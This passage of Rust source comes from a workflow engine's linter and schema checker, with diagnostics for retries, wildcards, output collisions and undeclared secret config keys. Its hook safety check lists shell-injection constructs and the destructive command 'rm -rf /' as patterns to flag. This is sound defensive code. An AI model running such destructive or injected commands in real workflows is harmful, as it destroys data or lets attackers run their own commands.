                code: "W009".to_string(),
                suggestion: Some("add memory = \"64G\" or appropriate value for high-thread workloads".to_string()),
                coercion_rule: None,
            });
        }

        // W010: Rule has checkpoint = true but no output files
        if rule.checkpoint && rule.output.is_empty() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: "rule has checkpoint = true but no output files".to_string(),
                rule: Some(rule.name.clone()),
                code: "W010".to_string(),
                suggestion: Some(
                    "add output files to the checkpoint rule, or remove checkpoint = true"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W012: Rule has retries but no retry_delay
        if rule.retries > 0 && rule.retry_delay.is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "rule has retries but no retry_delay — retries will execute immediately"
                    .to_string(),
                rule: Some(rule.name.clone()),
                code: "W012".to_string(),
                suggestion: Some(
                    "add retry_delay = \"10s\" to add a backoff between retry attempts".to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W013: Rule has on_failure but no retries
        if rule.on_failure.is_some() && rule.retries == 0 {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message:
                    "rule has on_failure hook but no retries — on_failure runs on first failure"
                        .to_string(),
                rule: Some(rule.name.clone()),
                code: "W013".to_string(),
                suggestion: Some(
                    "consider adding retries = 1 or more before triggering on_failure".to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W014: depends_on references non-existent rule
        for dep in &rule.depends_on {
            if !config.rules.iter().any(|r| r.name == *dep) {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!("depends_on references unknown rule '{}'", dep),
                    rule: Some(rule.name.clone()),
                    code: "W014".to_string(),
                    suggestion: Some(format!("check that rule '{}' exists in the workflow", dep)),
                    coercion_rule: None,
                });
            }
        }

        // W015: Rule extends a non-existent base rule
        if let Some(ref base) = rule.extends
            && !config.rules.iter().any(|r| r.name == *base)
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!("rule extends unknown base rule '{}'", base),
                rule: Some(rule.name.clone()),
                code: "W015".to_string(),
                suggestion: Some(format!("check that rule '{}' exists in the workflow", base)),
                coercion_rule: None,
            });
        }

        // W016: Environment uses unpinned specification
        if let Some(ref conda_env) = rule.environment.conda
            && !conda_env.ends_with(".lock")
            && !conda_env.ends_with(".lock.yml")
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message:
                    "conda environment file is not a lockfile — builds may not be reproducible"
                        .to_string(),
                rule: Some(rule.name.clone()),
                code: "W016".to_string(),
                suggestion: Some(format!(
                    "generate a lockfile with 'conda-lock -f {}' for reproducible builds",
                    conda_env
                )),
                coercion_rule: None,
            });
        }
        if let Some(ref pixi_env) = rule.environment.pixi
            && !pixi_env.ends_with(".lock")
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "pixi environment is not a lockfile — builds may not be reproducible"
                    .to_string(),
                rule: Some(rule.name.clone()),
                code: "W016".to_string(),
                suggestion: Some("use 'pixi.lock' for reproducible builds".to_string()),
                coercion_rule: None,
            });
        }

        // W020-W022: Hook command safety checks
        let dangerous_patterns = [
            ("$(", "command substitution"),
            ("`", "backtick substitution"),
            (";", "unconditional chaining"),
            ("\n", "newline injection"),
            ("rm -rf /", "dangerous deletion"),
        ];

        // W020: pre_exec safety
        if let Some(ref hook_cmd) = rule.pre_exec {
            for (pattern, desc) in &dangerous_patterns {
                if hook_cmd.contains(pattern) {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Warning,
                        message: format!("pre_exec contains {} pattern", desc),
                        rule: Some(rule.name.clone()),
                        code: "W020".to_string(),
                        suggestion: Some(
                            "remove dangerous shell constructs from pre_exec hook".to_string(),
                        ),
                        coercion_rule: None,
                    });
                    break;
                }
            }
        }

        // W021: on_success safety
        if let Some(ref hook_cmd) = rule.on_success {
            for (pattern, desc) in &dangerous_patterns {
                if hook_cmd.contains(pattern) {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Warning,
                        message: format!("on_success contains {} pattern", desc),
                        rule: Some(rule.name.clone()),
                        code: "W021".to_string(),
                        suggestion: Some(
                            "remove dangerous shell constructs from on_success hook".to_string(),
                        ),
                        coercion_rule: None,
                    });
                    break;
                }
            }
        }

        // W022: on_failure safety
        if let Some(ref hook_cmd) = rule.on_failure {
            for (pattern, desc) in &dangerous_patterns {
                if hook_cmd.contains(pattern) {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Warning,
                        message: format!("on_failure contains {} pattern", desc),
                        rule: Some(rule.name.clone()),
                        code: "W022".to_string(),
                        suggestion: Some(
                            "remove dangerous shell constructs from on_failure hook".to_string(),
                        ),
                        coercion_rule: None,
                    });
                    break;
                }
            }
        }

        // W027: `when` references a wildcard key no instance can ever bind
        // (issue #85 live incident: snparcher's
        // `when = "wildcard.input_type == 'srr'"` fired for a fastq cohort
        // whose group metadata declared no `input_type` — the unbound
        // comparison used to evaluate TRUE, running `download_sra` against
        // a literal `{accession}`). Unbound comparisons now evaluate
        // false, so a key outside the bindable vocabulary (standard
        // pair/group keys, declared metadata, [[values]] names) makes the
        // rule never run — worth a warning, never an error: metadata can
        // arrive at run time via a pairs/sample_groups file.
        if let Some(ref when) = rule.when
            && WHEN_WILDCARD_REF_RE.is_match(when)
        {
            let mut seen: std::collections::HashSet<String> = std::collections::HashSet::new();
            for cap in WHEN_WILDCARD_REF_RE.captures_iter(when) {
                let key = cap[1].to_string();
                if declared_wildcards.contains(&key) || !seen.insert(key.clone()) {
                    continue;
                }
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "when references 'wildcard.{key}' but no [[pairs]]/[[sample_groups]]/[[values]] can bind it — the condition evaluates false and the rule never runs"
                    ),
                    rule: Some(rule.name.clone()),
                    code: "W027".to_string(),
                    suggestion: Some(
                        "declare the key in a [[pairs]]/[[sample_groups]] metadata table or a [[values]] table, or check the spelling".to_string(),
                    ),
                    coercion_rule: None,
                });
            }
        }

        // W024: expandable wildcard with no declared source (issue #142 H3).
        // A `{sample}`/`{group}`/pair wildcard the engine can never expand —
        // no sample_pattern, [[sample_groups]], [[pairs]], [[values]], or
        // metadata declares it — stays LITERAL at run time: the shell
        // receives the raw text and may write a file literally named
        // `out_{sample}.txt`, silently producing wrong data with exit 0.
        // MEDIUM severity: a warning, not an error — `--samples <name>`
        // can declare samples at run time, and transform split variables
        // (`_`-prefixed) are engine-managed.
        if !can_never_run {
            // #529: `log`/`benchmark` are not fan-out trigger fields — a
            // literal `{sample}` there never fans out and renders as a
            // literal path at runtime, which is exactly the failure W024
            // warns about. Scan them too.
            //
            // Surfaces are tracked separately (issue #1463 F4): the old
            // single joined blob could not tell a shell token from an
            // output-path token, so the warning promised literal-file
            // execution even where `run` hard-fails on the output pattern.
            let surfaces: [(&'static str, String); 6] = [
                (
                    "shell command",
                    rule.shell.as_deref().unwrap_or("").to_string(),
                ),
                (
                    "script path",
                    rule.script.as_deref().unwrap_or("").to_string(),
                ),
                ("input path", rule.input.to_vec().join(" ")),
                ("output path", rule.output.to_vec().join(" ")),
                ("log path", rule.log.as_deref().unwrap_or("").to_string()),
                (
                    "benchmark path",
                    rule.benchmark.as_deref().unwrap_or("").to_string(),
                ),
            ];
            let mut order: Vec<String> = Vec::new();
            let mut by_surface: std::collections::BTreeMap<
                String,
                std::collections::BTreeSet<&'static str>,
            > = Default::default();
            for (surface, text) in &surfaces {
                for wc in crate::wildcard::extract_wildcards(text) {
                    if !by_surface.contains_key(&wc) {
                        order.push(wc.clone());
                    }
                    by_surface.entry(wc).or_default().insert(*surface);
                }
            }
            for wc in order {
                let declared_here = rule.scatter.as_ref().is_some_and(|s| s.variable == wc)
                    || ENGINE_PLACEHOLDERS.contains(&wc.as_str())
                    || declared_wildcards.contains(&wc)
                    || wc.starts_with('_');
                if declared_here {
                    continue;
                }
                let where_seen = &by_surface[&wc];
                // Consequence wording follows the SURFACE: an unbound
                // output wildcard is a pre-spawn hard failure, an input
                // path stays literal, and a shell token executes literally.
                let message = if where_seen.contains("output path") {
                    format!(
                        "wildcard '{{{wc}}}' has no declared source — it appears in an output \
                         path, which `run` rejects before spawning (output paths can never keep \
                         a literal placeholder); declare the source or remove it"
                    )
                } else if where_seen.contains("input path") {
                    format!(
                        "wildcard '{{{wc}}}' has no declared source — the input path stays \
                         literal at run time; declare the source or remove the placeholder"
                    )
                } else {
                    format!(
                        "wildcard '{{{wc}}}' has no declared source — it will stay literal at \
                         run time and files may be written literally named after the placeholder"
                    )
                };
                let mut suggestion =
                    "declare a source for the wildcard (sample_pattern in [config], \
                     [[sample_groups]], [[pairs]], or a [[values]] table), or remove the \
                     placeholder."
                        .to_string();
                // The most common shape is a missing `config.` prefix
                // (`{outdir}` for `{config.outdir}`) — name the fix.
                if config.get_config_value(&wc).is_some() {
                    suggestion.push_str(&format!(
                        " `{wc}` is declared under [config] — did you mean `{{config.{wc}}}`?"
                    ));
                }
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message,
                    rule: Some(rule.name.clone()),
                    code: "W024".to_string(),
                    suggestion: Some(suggestion),
                    coercion_rule: None,
                });
            }
        }
    }

    // W021: a script rule consumes another rule's declared output without
    // any ordering edge. Scripts are opaque to the DAG builder — their file
    // references form no edges — so the producer can race or starve the
    // consumer (live: auto-sra's script rules polled 00_/01_/02_
    // directories for 90 minutes before the FIFO fair-dispatch exposed the
    // missing depends_on). The check reads each script's CONTENT (relative
    // to the workflow file) and matches the literal prefix of other rules'
    // output patterns (up to the first wildcard; fully literal paths match
    // whole). Excluded when the ordering already exists (depends_on or an
    // inferred DAG edge). Without a script base dir (e.g. bare-config
    // callers) the content scan is skipped — the script path itself is
    // still matched.
    //
    // This is a single cross-rule pass: it lived inside the per-rule loop
    // until the duplication it caused was caught live (an N-rule workflow
    // emitted the same diagnostic N times; pinned by
    // lint_w021_script_edge_reported_once_regardless_of_rule_count).
    {
        for rule in &config.rules {
            let Some(script_path) = rule.script.as_deref() else {
                continue;
            };
            // The DAG dependency set depends only on the consuming rule,
            // so resolve it once per rule instead of once per producer.
            let dag_deps: Option<Vec<String>> =
                dag.as_ref().and_then(|d| d.dependencies(&rule.name).ok());
            let has_edge = |producer: &str| {
                rule.depends_on.iter().any(|d| d == producer)
                    || dag_deps
                        .as_ref()
                        .is_some_and(|deps| deps.iter().any(|d| d == producer))
            };
            let mut scanned = script_path.to_string();
            if let Some(base) = script_base {
                // Stat-first regular-file gate (issue #714, pattern from
                // #695/#706): read on a writer-less FIFO blocks the format
                // run.
                let script_file = base.join(script_path);
                if std::fs::metadata(&script_file)
                    .map(|m| m.is_file())
                    .unwrap_or(false)
                    && let Ok(content) = std::fs::read_to_string(&script_file)
                {
                    scanned.push('\n');
                    scanned.push_str(&content);
                }
            }
            for producer in &config.rules {
                if producer.name == rule.name || has_edge(&producer.name) {
                    continue;
                }
                for output in &producer.output {
                    // The literal prefix up to the first wildcard; a
                    // fully literal path matches itself. Prefixes under
                    // 4 chars are too generic to flag.
                    let prefix: &str = output
                        .split(['{', '*', '['])
                        .next()
                        .unwrap_or(output)
                        .trim_end_matches('/');
                    if prefix.len() < 4 || !scanned.contains(prefix) {
                        continue;
                    }
                    diagnostics.push(Diagnostic {
                        severity: Severity::Warning,
                        message: format!(
                            "script of rule '{}' references output path '{}' of rule '{}' without an ordering edge",
                            rule.name, output, producer.name
                        ),
                        rule: Some(rule.name.clone()),
                        code: "W021".to_string(),
                        suggestion: Some(format!(
                            "add depends_on = [\"{}\"] to '{}' — script references form no DAG edges",
                            producer.name, rule.name
                        )),
                        coercion_rule: None,
                    });
                }
            }
        }
    }

    // Shared helpers for the cross-rule passes (W031/W033).

    /// Canonical form of a dataflow template: every `{...}`
    /// placeholder replaced with `{}` so differently-named wildcards
    /// still unify. Literal paths canonicalize to themselves.
    fn canonical_template(pattern: &str) -> String {
        crate::wildcard::canonical_template(pattern)
    }

    /// A `when` gate that can actually disable the rule. `None`,
    /// empty, and the literal `true` leave the rule always-on;
    /// `false` keeps the gate meaningful (the producer's files can
    /// never exist — consumers still break, and a gated consumer
    /// never runs — nothing breaks).
    fn meaningful_gate(when: Option<&str>) -> bool {
        when.map(str::trim)
            .is_some_and(|w| !w.is_empty() && !w.eq_ignore_ascii_case("true"))
    }

    /// Byte position of the single top-level (paren-depth- and
    /// quote-aware) occurrence of `op` in `s`, or `None`. Mirrors the
    /// executor's `find_top_level_op` split semantics so a gate the lint
    /// calls complementary is one the evaluator also reads as a single
    /// comparison.
    fn find_top_level_cmp(s: &str, op: &str) -> Option<usize> {
        let op_bytes = op.as_bytes();
        let op_len = op_bytes.len();
        let bytes = s.as_bytes();
        let mut depth: i32 = 0;
        let mut in_single = false;
        let mut in_double = false;
        let n = bytes.len();
        let mut i = 0usize;
        while i < n {
            match bytes[i] {
                b'\'' if !in_double => in_single = !in_single,
                b'"' if !in_single => in_double = !in_double,
                b'(' if !in_single && !in_double => depth += 1,
                b')' if !in_single && !in_double => depth -= 1,
                _ => {}
            }
            if !in_single
                && !in_double
                && depth == 0
                && i + op_len <= n
                && &bytes[i..i + op_len] == op_bytes
            {
                return Some(i);
            }
            i += 1;
        }
        None
    }

    /// Complementary empty-string gates (issue #860): writer A gated
    /// `X != ''` and writer B gated `X == ''` on the SAME expression.
    /// Each rule runs exactly when the other does not, so the pair never
    /// executes concurrently and the collision is not reachable at
    /// runtime — W033 downgrades to an informational note instead of a
    /// warning. Deliberately narrow: a single top-level `==`/`!=`
    /// (no compound `&&`/`||`, no parentheses) whose LHS is a BARE
    /// `config.<name>`/`wildcard.<name>` reference and whose RHS is an
    /// empty-string literal (`''` or `""`), LHS identical after
    /// trimming. The bare-reference restriction is load-bearing: the
    /// executor's ops loop gives `==`/`!=` exact complement semantics
    /// only for those two LHS prefixes — anything else (compound
    /// `||`/`&&` disjunctions, function calls like `file_exists(...)`,
    /// bare truthiness) short-circuits on the other operand or falls
    /// through to the default-Yes verdict, so both gates can be true at
    /// runtime and the collision stays reachable. `!=`/`==` is the only
    /// complement pair this proves (`>`/`<` etc. leave a gap); unquoted
    /// or non-empty RHS leaves it open (an unbound variable stays
    /// literal text at bake time).
    fn complementary_empty_gates(when_a: &str, when_b: &str) -> Option<String> {
        let parse = |when: &str| -> Option<(bool, String)> {
            let trimmed = when.trim();
            let ne = find_top_level_cmp(trimmed, "!=");
            let eq = find_top_level_cmp(trimmed, "==");
            // Exactly one of the two operators: zero means this is not a
            // simple comparison (compound truthiness), two would be an
            // operator inside a string or repeated comparisons — both
            // outside the provable shape.
            match (ne, eq) {
                (Some(pos), None) | (None, Some(pos)) => {
                    let is_ne = ne.is_some();
                    let lhs = trimmed[..pos].trim();
                    let rhs = trimmed[pos + 2..].trim();
                    // RHS must be the empty-string literal (`''`/`""`);
                    // LHS must be a bare `config.<name>`/`wildcard.<name>`
                    // reference — the only forms the evaluator compares
                    // with exact complement semantics.
                    let rhs_empty = rhs == "''" || rhs == "\"\"";
                    let bare_ref = lhs
                        .strip_prefix("config.")
                        .or_else(|| lhs.strip_prefix("wildcard."))
                        .is_some_and(|name| {
                            !name.is_empty()
                                && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                        });
                    if rhs_empty && bare_ref {
                        Some((is_ne, lhs.to_string()))
                    } else {
                        None
                    }
                }
                _ => None,
            }
        };
        let (is_ne_a, lhs_a) = parse(when_a)?;
        let (is_ne_b, lhs_b) = parse(when_b)?;
        if is_ne_a != is_ne_b && lhs_a == lhs_b {
            Some(lhs_a)
        } else {
            None
        }
    }

    // W031: consumer reads the output of a when-gated producer without a
    // when gate of its own (issue #319). When the
    // producer's gate is off, the producer writes nothing, and the
    // consumer's inputs cannot be resolved at plan time (dry-run `input ✗`)
    // or the workflow fails outright. Live incidents from the 24-repo
    // production audit: rnaseq multiqc unconditionally consuming pseudo
    // aligner outputs (fixed as multiqc/multiqc_pseudo when-gated
    // variants), clindet tumor-only prep reading paired-only metrics,
    // eager hostremoval referencing mapper-gated outputs.
    //
    // Match key: the consumer's `input`/`expand_inputs` template equals a
    // gated producer's `output` entry (or its `output_pattern`) after
    // canonicalizing every `{...}` placeholder to `{}` — the same raw
    // template equality the DAG builder's first inference step uses, so
    // every flagged pair is a real template-level dataflow edge. Literal
    // paths are included: a literal input of a when-gated producer is the
    // same hazard as a wildcard one (gate off ⇒ the file never appears ⇒
    // the consumer cannot resolve its input), just without the expansion
    // step in between.
    //
    // Deliberate exclusions (issue #319):
    // - consumer with any meaningful when gate — the when-gated variant
    //   pair is the repair idiom, not the defect (a `when = "false"`
    //   consumer never runs, so nothing breaks either);
    // - optional consumers (`optional = true`, `"any"`) — the engine
    //   skips/"any"-gates them on missing inputs by design, the declared
    //   alternative-input pattern (eager samtools_filter idiom);
    // - consumers with `input_groups` — the disk-discovery + declared
    //   fallback idiom (atacseq baseline fallback) tolerates absence.
    // depends_on-only relationships never reach this check: they match no
    // input template against an output template.

    let mut gated_producer_templates: Vec<(&str, String, &str)> = Vec::new();
    for producer in &config.rules {
        if !meaningful_gate(producer.when.as_deref()) {
            continue;
        }
        for output in producer.output.iter() {
            gated_producer_templates.push((
                &producer.name,
                canonical_template(&expand_config_vars_in_path(output, &config.config)),
                output.as_str(),
            ));
        }
        if let Some(ref pattern) = producer.output_pattern {
            gated_producer_templates.push((
                &producer.name,
                canonical_template(&expand_config_vars_in_path(pattern, &config.config)),
                pattern.as_str(),
            ));
        }
    }

    let mut flagged_pairs: std::collections::HashSet<(&str, &str)> =
        std::collections::HashSet::new();
    for consumer in &config.rules {
        if meaningful_gate(consumer.when.as_deref())
            || consumer.optional.is_optional()
            || !consumer.input_groups.is_empty()
        {
            continue;
        }
        let mut consumer_templates: Vec<&str> = Vec::new();
        consumer_templates.extend(consumer.input.iter().map(String::as_str));
        consumer_templates.extend(
            consumer
                .expand_inputs
                .iter()
                .map(|expand| expand.pattern.as_str()),
        );
        for consumer_input in consumer_templates {
            let consumer_template =
                canonical_template(&expand_config_vars_in_path(consumer_input, &config.config));
            for (producer_name, producer_template, producer_output) in &gated_producer_templates {
                if *producer_name == consumer.name
                    || consumer_template != *producer_template
                    || !flagged_pairs.insert((producer_name, consumer.name.as_str()))
                {
                    continue;
                }
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "producer '{producer_name}' is when-gated, but consumer '{}' expands its output '{producer_output}' unconditionally",
                        consumer.name
                    ),
                    rule: Some(consumer.name.clone()),
                    code: "W031".to_string(),
                    suggestion: Some(format!(
                        "split '{}' into when-gated variants (see the multiqc/multiqc_pseudo idiom) or add a when gate matching '{producer_name}'",
                        consumer.name
                    )),
                    coercion_rule: None,
                });
            }
        }
    }

    // W033: two rules declare outputs that canonicalize to the same
    // template. Every writer of a path writes ALL instances of it (both
    // rules are scheduled for every matching expansion and race on the same
    // file), so the last writer wins and provenance is silently wrong.
    // Live proof (v0.20.1): two rules writing `variants/{smp}.vcf` and
    // `variants/{sample}.vcf` passed validate/lint/graph and both executed,
    // the second overwriting the first — while troubleshooting.md promised
    // the engine "reports an `Output pattern collision` error and refuses
    // to run". That dormant check was removed (W033 supersedes it): it
    // required BOTH outputs to contain wildcards and compared raw
    // templates, so differently-named wildcards never matched.
    //
    // Deliberately a WARNING, not an error: multi-producer outputs are a
    // supported feature (shared staging directories, multi-tool fan-ins —
    // the DAG's `output_to_node` map keeps every producer by design).
    // Identical literals also flag (two rules writing the same literal
    // path); a literal whose canonical shape differs from a wildcard
    // template is a distinct path and stays unflagged.
    // Writers carry their rule's raw `when` gate (pre-expansion: the
    // lint view of the condition, before wildcard baking) so the
    // pairwise loop can tell a reachable collision from an exclusive
    // pair of alternatives (issue #860).
    let mut writers: Vec<(&str, String, &str, Option<&str>)> = Vec::new();
    for rule in &config.rules {
        // A scatter rule fanned out over zero values writes zero
        // instances (issue #616) — its template colliding with another
        // rule's is noise (9 W033 hits in the enrichment repo came from
        // this), and the "gate one with `when`" suggestion cannot apply.
        // Same semantics as the E010/W020 gate above (shared
        // `scatter_fan_out_is_empty` predicate): declared `values` win,
        // and an unresolvable `values_from` conservatively keeps the rule
        // in the comparison (validate treats it as a typo to surface, not
        // as an empty fan-out).
        let scatter_empty = config.scatter_fan_out_is_empty(rule);
        if scatter_empty {
            continue;
        }
        for output in rule.output.iter() {
            // `{config.*}` placeholders are resolved against the parsed
            // config before canonicalization so config-routed outputs
            // collide with their literal-shape counterparts (the same
            // fix info's dir extraction got): `{config.out_dir}/x` with
            // out_dir = "results" must collide with `results/x`, and
            // `{config.a}/x` vs `{config.b}/x` must not collide when the
            // values differ.
            writers.push((
                &rule.name,
                canonical_template(&expand_config_vars_in_path(output, &config.config)),
                output.as_str(),
                rule.when.as_deref(),
            ));
        }
        if let Some(ref pattern) = rule.output_pattern {
            writers.push((
                &rule.name,
                canonical_template(&expand_config_vars_in_path(pattern, &config.config)),
                pattern.as_str(),
                rule.when.as_deref(),
            ));
        }
    }

    let mut flagged_pairs: std::collections::HashSet<(&str, &str)> =
        std::collections::HashSet::new();
    for (idx, (rule_a, template_a, raw_a, when_a)) in writers.iter().enumerate() {
        for (rule_b, template_b, raw_b, when_b) in writers.iter().skip(idx + 1) {
            if rule_a == rule_b
                || template_a != template_b
                || !flagged_pairs.insert((rule_a, rule_b))
            {
                continue;
            }
            // Both writers meaningfully gated and syntactically
            // complementary on the same expression (issue #860): the
            // pair never runs concurrently, so the collision cannot
            // happen — an informational note replaces the warning (the
            // wgs_coverage/wes_coverage-style idiom). Every other shape
            // keeps the plain warning.
            let exclusive = if meaningful_gate(*when_a) && meaningful_gate(*when_b) {
                complementary_empty_gates(
                    when_a.expect("meaningful gate is Some"),
                    when_b.expect("meaningful gate is Some"),
                )
            } else {
                None
            };
            let (severity, message, suggestion) = if let Some(expr) = exclusive {
                (
                    Severity::Info,
                    format!(
                        "output collision (unreachable): rules '{rule_a}' ('{raw_a}') and '{rule_b}' ('{raw_b}') write the same path, but their `when` gates are complementary on '{expr}' — collision is not reachable at runtime",
                    ),
                    "no action needed; keep the complementary gates in sync if either writer changes"
                        .to_string(),
                )
            } else {
                (
                    Severity::Warning,
                    format!(
                        "output collision: rules '{rule_a}' ('{raw_a}') and '{rule_b}' ('{raw_b}') write the same path"
                    ),
                    "if both rules must stay, gate one with `when` (the intended-writer idiom) or route one to a distinct output directory"
                        .to_string(),
                )
            };
            diagnostics.push(Diagnostic {
                severity,
                message,
                rule: Some((*rule_a).to_string()),
                code: "W033".to_string(),
                suggestion: Some(suggestion),
                coercion_rule: None,
            });
        }
    }

    // W032 (issue #324 F-5): config keys whose NAMES suggest secrets but
    // are not declared sensitive. Undeclared values land in plaintext in
    // command records, stderr tails, and the checkpoint — credential
    // leakage on shared clusters and in CI artifacts. The declared path
    // (sensitive = true) routes the value through env injection and masks
    // it everywhere, so this is a one-line declaration away.
    //
    // The pattern is anchored rather than a bare substring so that keys
    // like `tokenize` / `password_length_hint` don't false-positive
    // (issue #335 finding 1) while `api_token`, `db_password`, `ssh_key`
    // and even bare `token` / `secret` still match:
    // - `\b`-alternation covers bare and word-adjacent forms (`token`,
    //   `api_key`); `_` is a word character, so `tokenize` (no boundary
    //   before "ize") and `password_length_hint` (no boundary after
    //   "password") fall out naturally.
    // - The `[_-]`-prefixed segment alternative covers underscore-adjacent
    //   forms the \b pass misses (`db_password` — no \b before "password"
    //   mid-identifier) while still requiring the word to end at a segment
    //   boundary or key end, so `password_length_hint` stays unflagged.
    {
        static SECRET_KEY_RE: LazyLock<Regex> = LazyLock::new(|| {
            Regex::new(
                r"(?i)\b(token|secret|passwd|password|credential|api[_-]?key|access[_-]?key|private[_-]?key|ssh[_-]?key|key)\b|[_-](?i:token|secret|passwd|password|credential|key)([_-]|$)",
            )
            .expect("valid secret-key regex")
        });
        // Sorted: `config` is a HashMap and the diagnostic order must not
        // wobble between runs (consumer list outputs are diffed).
        let mut config_keys: Vec<&String> = config.config.keys().collect();
        config_keys.sort();
        for key in config_keys {
            let declared_sensitive = config.config_meta.get(key).is_some_and(|def| def.sensitive);
            if declared_sensitive || !SECRET_KEY_RE.is_match(key) {
                continue;
            }
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "config key '{key}' looks like a secret but is not declared sensitive — its value lands in plaintext in command records, logs, and the checkpoint"
                ),
                rule: None,
                code: "W032".to_string(),
                suggestion: Some(format!(
                    "declare it as {key} = {{ default = \"...\", sensitive = true }} so the value is env-routed and masked on disk"
                )),
                coercion_rule: None,
            });
        }
    }

    diagnostics
}

/// Statistics about a workflow configuration.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WorkflowStats {
    /// Total number of rules.
    pub rule_count: usize,
    /// Number of rules with shell commands.
    pub shell_rules: usize,
    /// Number of rules with script files.
    pub script_rules: usize,
    /// Number of DAG edges (dependencies).
    pub dependency_count: usize,
    /// Number of parallel groups.
    pub parallel_groups: usize,
    /// Maximum depth of the DAG.
    pub max_depth: usize,
    /// Environment types used.
    pub environments: Vec<String>,
    /// Total declared threads across all rules.
    pub total_threads: u32,
    /// Number of unique wildcards.
    pub wildcard_count: usize,
    /// Wildcard names found.
    pub wildcard_names: Vec<String>,
}

/// Compute statistics for a workflow configuration.
pub fn workflow_stats(config: &WorkflowConfig) -> WorkflowStats {
    let mut environments = Vec::new();
    let mut total_threads: u32 = 0;
    let mut wildcard_names = Vec::new();
    let mut shell_rules = 0;
    let mut script_rules = 0;

    for rule in &config.rules {
        let kind = rule.environment.kind();
        if kind != "system" && !environments.contains(&kind.to_string()) {
            environments.push(kind.to_string());
        }
        total_threads = total_threads.saturating_add(rule.effective_threads());

        if rule.shell.is_some() {
            shell_rules += 1;
        }
        if rule.script.is_some() {
            script_rules += 1;
        }

        for wc in rule.wildcard_names() {
            if !wildcard_names.contains(&wc) {
                wildcard_names.push(wc);
            }
        }
    }

    let (dependency_count, parallel_groups, max_depth) = match WorkflowDag::from_rules_with_config(
        &config.rules,
        &config.config_placeholder_values(),
    ) {
        Ok(dag) => {
            let groups = dag.parallel_groups().unwrap_or_default();
            // Depth = level count, the same definition `DagMetrics`
            // uses for "Depth"/"Critical path: N steps" — a
            // single-node DAG is one level deep, not zero. The two
            // disagreed by one before (dag.rs used `groups.len()`).
            (dag.edge_count(), groups.len(), groups.len())
        }
        Err(_) => (0, 0, 0),
    };

    environments.sort();
    wildcard_names.sort();

    WorkflowStats {
        rule_count: config.rules.len(),
        shell_rules,
        script_rules,
        dependency_count,
        parallel_groups,
        max_depth,
        environments,
        total_threads,
        wildcard_count: wildcard_names.len(),
        wildcard_names,
    }
}

/// Verify that a TOML string conforms to the .oxoflow schema.
///
/// This is a lighter-weight check than full parsing — it verifies the
/// presence of required sections and correct types without constructing
/// a full WorkflowConfig. `oxo-flow validate` runs it on the raw file
/// text: S006 (unknown top-level section, checked against the parser's
/// own E017 whitelist) is only reachable through this pass, because the
/// parsed config cannot retain unknown keys (issue #470).
pub fn verify_schema(toml_content: &str) -> ValidationResult {
    let mut diagnostics = Vec::new();

    let table: toml::Table = match toml::from_str(toml_content) {
        Ok(t) => t,
        Err(e) => {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!("invalid TOML syntax: {}", e),
                rule: None,
                code: "S001".to_string(),
                suggestion: None,
                coercion_rule: None,
            });
            return ValidationResult {
                valid: false,
                diagnostics,
                format_version: FORMAT_VERSION.to_string(),
            };
        }
    };

    // S002: [workflow] section is required
    if !table.contains_key("workflow") {
        diagnostics.push(Diagnostic {
            severity: Severity::Error,
            message: "[workflow] section is required".to_string(),
            rule: None,
            code: "S002".to_string(),
            suggestion: Some("add a [workflow] section with at least a name field".to_string()),
            coercion_rule: None,
        });
    } else if let Some(wf) = table.get("workflow").and_then(|v| v.as_table()) {
        // S003: workflow.name is required
        if !wf.contains_key("name") {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: "workflow.name is required".to_string(),
                rule: None,
                code: "S003".to_string(),
                suggestion: Some(
                    "add name = \"my-workflow\" to the [workflow] section".to_string(),
                ),
                coercion_rule: None,
            });
        }
    }

    // S004: rules must be an array of tables
    if let Some(rules) = table.get("rules") {
        if !rules.is_array() {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: "[[rules]] must be an array of tables".to_string(),
                rule: None,
                code: "S004".to_string(),
                suggestion: Some("use [[rules]] syntax for rule definitions".to_string()),
                coercion_rule: None,
            });
        } else if let Some(arr) = rules.as_array() {
            for (i, item) in arr.iter().enumerate() {
                if !item.is_table() {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Error,
                        message: format!("rules[{}] must be a table", i),
                        rule: None,
                        code: "S004".to_string(),
                        suggestion: None,
                        coercion_rule: None,
                    });
                } else if let Some(t) = item.as_table()
                    && !t.contains_key("name")
                {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Error,
                        message: format!("rules[{}].name is required", i),
                        rule: None,
                        code: "S005".to_string(),
                        suggestion: Some("add a name field to each [[rules]] entry".to_string()),
                        coercion_rule: None,
                    });
                }
            }
        }
    }

    // S006: unknown top-level keys. The list is the parser's own E017
    // whitelist (`config::known_keys::TOP_LEVEL_KEYS`) — keeping one source
    // of truth: a hand-copied lint list drifted and flagged the documented
    // `[[values]]` / `metadata` / `references` / `reference_dir` / `webhook`
    // sections as unknown while they parsed fine.
    let known_keys = crate::config::TOP_LEVEL_KEYS;
    for key in table.keys() {
        if !known_keys.contains(&key.as_str()) {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!("unknown top-level section: '{}'", key),
                rule: None,
                code: "S006".to_string(),
                suggestion: Some(format!("remove or rename '{}' — it is not recognized", key)),
                coercion_rule: None,
            });
        }
    }

    // S007: Warn if format_version is present but unrecognized
    if let Some(wf) = table.get("workflow").and_then(|v| v.as_table())
